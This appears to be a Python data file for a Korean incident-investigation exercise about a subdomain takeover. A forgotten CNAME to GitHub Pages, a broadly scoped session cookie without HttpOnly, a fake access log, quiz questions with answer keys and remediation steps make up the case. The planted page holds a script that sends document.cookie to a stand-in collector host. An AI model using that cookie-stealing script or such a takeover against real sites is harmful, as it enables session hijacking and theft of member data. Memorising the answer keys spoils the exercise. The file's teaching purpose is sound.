"""사고 조사 연습의 열한 번째 사건: 끝난 이벤트 사이트의 DNS를 지우지 않아, 남이 그 주소를 차지하고 로그인 쿠키를 읽어 갔다."""

OLD, HOME, COLLECT = "event.shop.example", "my-shop.github.io", "gift-count.example"
OFFICE, THIEF, LOOT = "192.0.2.40", "203.0.113.88", "/admin/export/members-20270122.sql"

RECORDS = f"""\
shop.example.          300 IN A     192.0.2.10
www.shop.example.      300 IN CNAME shop.example.
{OLD}.    300 IN CNAME {HOME}.
shop.example.          300 IN TXT   "v=spf1 include:_spf.google.com -all"
_dmarc.shop.example.   300 IN TXT   "v=DMARC1; p=reject; rua=mailto:dmarc@shop.example"
"""
HEADERS = """\
HTTP/1.1 302 Found
Date: Fri, 22 Jan 2027 00:58:12 GMT
Content-Type: text/html; charset=utf-8
Location: /admin
Set-Cookie: session=5d41402abc4b2a76b9719d911017c592; Path=/; Domain=shop.example; Secure; SameSite=Lax
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
Cache-Control: no-store
"""
PAGE = f"""\
<!DOCTYPE html>
<html lang="ko">
<head>
  <meta charset="utf-8">
  <title>새해 감사 이벤트</title>
</head>
<body>
  <h1>새해 감사 이벤트</h1>
  <p>쇼핑몰을 찾아 주셔서 고맙습니다. 당첨 결과를 확인하고 있습니다.</p>
  <script>
    fetch("https://{COLLECT}/c?d=" + encodeURIComponent(document.cookie), {{ mode: "no-cors" }});
  </script>
</body>
</html>
"""


def _log() -> str:
    staff, thief = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/143.0", "Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0"
    rows = [("09:58:05", OFFICE, "GET /login", 200, 2210, staff), ("09:58:12", OFFICE, "POST /login", 302, 0, staff), ("09:58:13", OFFICE, "GET /admin", 200, 8120, staff),
            ("10:04:31", OFFICE, "GET /admin/inquiries", 200, 6402, staff), ("10:05:02", OFFICE, "GET /admin/inquiries/8812", 200, 3920, staff),
            ("10:07:44", THIEF, "GET /admin", 200, 8120, thief), ("10:08:20", THIEF, "GET /admin/members", 200, 15310, thief), ("10:09:03", THIEF, f"GET {LOOT}", 200, 4_918_224, thief),
            ("10:15:27", OFFICE, "GET /admin/orders", 200, 9044, staff)]
    return "".join(f'{ip} - - [22/Jan/2027:{at} +0900] "{asked} HTTP/1.1" {status} {size} "-" "{agent}"\n' for at, ip, asked, status, size, agent in rows)


ACCESS = _log()
CLUES = [
    ("단서 1. 도메인의 DNS 레코드", "`shop.example`에 등록된 이름들입니다. 이벤트 사이트는 지난가을에 끝났고, 그때 GitHub Pages에 올렸던 파일은 저장소째 지웠습니다.", RECORDS, "dns_tool"),
    ("단서 2. 로그인했을 때의 응답", "쇼핑몰(`shop.example`)의 관리자가 로그인할 때 서버가 보낸 머리글입니다.", HEADERS, "header_tool"),
    ("단서 3. 이벤트 주소에 지금 뜨는 페이지", f"`https://{OLD}`를 열면 나오는 페이지의 소스입니다. 쇼핑몰에는 이 파일을 만든 사람이 없습니다.", PAGE, "page_analyzer"),
    ("단서 4. 관리자 화면의 접속 기록", f"1월 22일 오전의 기록입니다. 회사의 주소는 `{OFFICE}`이고, 시각은 한국 시간입니다.", ACCESS, "log_checker"),
]
QUESTIONS = [
    ("이제 쓰지 않는데 DNS에 남아 있던 이름은?", [OLD, f"https://{OLD}"], "단서 1에서 우리 서버가 아닌 곳을 가리키는 이름입니다.",
     "저장소는 지웠지만 이름은 그대로 GitHub를 가리켰습니다. 이런 이름은 인증서 공개 기록이나 자동 도구로 쉽게 찾습니다."),
    ("그 이름이 가리키는 곳은?", [HOME], "`CNAME` 뒤에 적힌 이름입니다.",
     "GitHub Pages는 어느 저장소가 그 이름을 쓰겠다고 적었는지로 보여 줄 사이트를 고릅니다. 우리 저장소가 없어지자 다른 사람이 자기 저장소에 이 이름을 적었습니다."),
    ("로그인 쿠키를 하위 도메인 모두에 보내게 한 속성의 이름은?", ["Domain", "Domain=shop.example"], "단서 2의 `Set-Cookie`에서 주소가 적힌 속성입니다.",
     "이 속성이 없으면 쿠키는 `shop.example`에만 갑니다. 적는 순간 `event.`를 비롯한 모든 하위 도메인이 받습니다."),
    ("스크립트가 쿠키를 읽지 못하게 막는데 빠져 있던 속성은?", ["HttpOnly"], "도구로 단서 2를 열면 빠진 속성을 알려 줍니다.",
     "`SameSite=Lax`는 도움이 되지 않았습니다. 하위 도메인은 같은 사이트로 치기 때문입니다."),
    ("훔친 쿠키를 받은 사이트는?", [COLLECT, f"https://{COLLECT}"], "단서 3의 스크립트가 `document.cookie`를 보내는 곳입니다.", "페이지는 당첨 결과를 보여 주는 척하지만, 열자마자 쿠키를 보냅니다."),
    ("로그인 화면을 거치지 않고 관리자 화면을 연 IP는?", [THIEF], "단서 4에서 `/login` 없이 `/admin`이 200으로 열린 곳입니다.",
     "훔친 쿠키가 있으면 비밀번호도 2단계 인증도 묻지 않습니다. 직원이 문의 글의 링크를 연 지 3분도 지나지 않았습니다."),
    ("내려받은 파일의 주소는?", [LOOT, LOOT.rsplit("/", 1)[1]], "크기가 가장 큰 응답을 보세요.", "약 4.9MB의 회원 목록입니다."),
]
STORY = [("지난가을", "이벤트가 끝나 GitHub 저장소를 지웁니다. DNS의 이름은 잊습니다."), ("1월 중순", f"누군가 자기 저장소에 `{OLD}`를 적어 그 주소를 차지합니다. HTTPS 인증서도 정상으로 나옵니다."),
         ("1월 22일 09:58", "직원이 관리자로 로그인합니다."), ("10:05", f"직원이 고객 문의 8812번에 적힌 `{OLD}` 링크를 엽니다. 우리 도메인이라 의심하지 않습니다. 쿠키가 `{COLLECT}`로 갑니다."),
         ("10:07:44", f"`{THIEF}`가 그 쿠키로 관리자 화면을 엽니다."), ("10:09:03", "회원 목록을 내려받습니다.")]
TODO = [f"DNS에서 `{OLD}`를 지웁니다. 가리키는 곳을 없애기 전에 DNS부터 지우는 순서를 정해 둡니다.", "모든 로그인을 끊습니다. 비밀번호를 바꾸는 것만으로는 이미 나간 쿠키가 막히지 않을 수 있습니다.",
        "쿠키에서 `Domain`을 빼고 `HttpOnly`를 넣습니다. 이름을 `__Host-session`으로 바꾸면 브라우저가 `Domain`이 붙은 쿠키를 받지 않습니다.",
        "GitHub에서 도메인을 인증해 두면 다른 계정이 그 도메인의 이름을 Pages에 쓰지 못합니다.", "DNS에 남은 이름을 모두 적어 놓고, 지금도 우리 것을 가리키는지 하나씩 확인합니다.",
        "회원 목록 내보내기처럼 큰 일은 비밀번호를 다시 묻습니다.", "회원의 정보가 나갔으니 기한 안에 신고하고 회원에게 알립니다."]
